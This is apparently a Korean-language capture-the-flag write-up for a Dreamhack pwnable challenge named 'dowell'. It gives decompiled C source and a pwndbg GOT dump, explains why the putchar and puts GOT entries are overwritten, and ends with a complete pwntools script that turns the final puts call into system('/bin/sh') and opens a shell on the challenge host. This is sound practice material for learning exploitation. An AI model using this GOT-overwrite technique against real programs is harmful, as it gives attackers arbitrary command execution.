# dowell
금일은 dowell이란 문제를 풀어봤다
해당 문제는 짐작하던대로 got overwrite 문제였으며
puts을 system(/bin/sh)으로 바꾸면 됐던 문제였음

but 
디버깅중에 문제가 생겨 질문에서
set follow-fork-mode parent
해당 명령어를 가져왔음 먼지 몰라도 유용해서 일단 복사해둬서 사용할 예정 나중에 AI한테 물어볼 예정임
AI한테 물어보니 리눅스는 
+ Parent: 기존 프로세스(부모)
+ Child: 새롭게 생성된 프로세스(자식)
으로 나누어지는데 저 명령어에서 끝을 나눈거라고 함

보통 자식한테 많이 나와서 부모를 기본 디버깅으로 저장해두고 쓴다고 함

## 소스 코드
''' c  
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char *s[2]; // [rsp+0h] [rbp-10h] BYREF

  s[1] = (char *)__readfsqword(0x28u);
  setvbuf(stdin, nullptr, 2, 0);
  setvbuf(stdout, nullptr, 2, 0);
  setvbuf(stderr, nullptr, 2, 0);
  system(st); <- system@plt 생성>
  printf("one chance for flag");
  putchar(10);<- puts 덮을때 애 부터 먼저 덮어서 /bin/sh 가능하게 함>
  printf("pt: ");
  __isoc99_scanf("%d", s);<- putchar 덮기>
  printf("input: ");
  __isoc99_scanf("%s", s[0]);<- binsh + system>
  printf("your input:");
  puts(s[0]);<- system(/bin/sh)>
  return 0;
}
'''
### overwrite address
    __isoc99_scanf("%d", &str);
    printf("input: ");
    __isoc99_scanf("%s", str);
    printf("your input:");
    puts(str);
이거는 다른 디버깅 프로그램으로 디버깅한 모습임
해당 코드를 보면 첫 scanf가 & 주소 연산자로 되어 있음 해당 연산자로 인해서 우리는 str의 입력 받는 주소를 조절 할 수 있음



### putchar 으로 덮기
pwndbg> got
Filtering out read-only entries (display them with -r or --show-readonly)

State of the GOT of /workspaces/pwnable-study/re_test/dowell/deploy/prob:
GOT protection: Partial RELRO | Found 7 GOT entries passing the filter
[0x404018] putchar@GLIBC_2.2.5 -> 0x7ffff7e21ba0 (putchar) ◂— endbr64
[0x404020] puts@GLIBC_2.2.5 -> 0x401040 ◂— endbr64
[0x404028] __stack_chk_fail@GLIBC_2.4 -> 0x401050 ◂— endbr64
[0x404030] system@GLIBC_2.2.5 -> 0x7ffff7ded2e0 (system) ◂— endbr64
[0x404038] printf@GLIBC_2.2.5 -> 0x7ffff7df5080 (printf) ◂— endbr64
[0x404040] setvbuf@GLIBC_2.2.5 -> 0x7ffff7e202d0 (setvbuf) ◂— endbr64
[0x404048] __isoc99_scanf@GLIBC_2.7 -> 0x7ffff7df4da0 (__isoc99_scanf) ◂— endbr64
우리가 사용할 수 있는 got이 이렇게 있지만 구지 putchar으로 덮는 이유는 

puts로 바로 덮으면 구조가
-------------------------
ㅣ   putchar            ㅣ
ㅣ   puts <- (binsh)    ㅣ
ㅣ   fail <- (system)   ㅣ
ㅣ------------------------
가 되어서 fail이 호출해야 system(/bin/sh)가 되지만 putchar부터 덮으면
-------------------------
ㅣ   putchar <- (binsh) ㅣ
ㅣ   puts  <- (system)  ㅣ
ㅣ   fail               ㅣ
ㅣ------------------------
으로 되어서 puts을 호추하면 system@plt 가 호출되며 자동적으로 s[0]으로 입력 받기 때문에 
bin/sh NULL system@plt 로 받아 지기 때문에
s[0]에는 /bin/sh 문자열이 들어가짐

## 익스 

from pwn import *

e = ELF('./prob')
#p = process('./prob')
p = remote('host3.dreamhack.games', 16226)
# 1. str = 0x404018
p.sendlineafter(b'pt: ', b'4210712')

# 2. /bin/sh + puts@got overwrite
payload = b'/bin/sh\x00'
payload += p64(e.plt['system'])

p.sendlineafter(b'input: ', payload)

# 3. 쉘 대화
p.interactive()

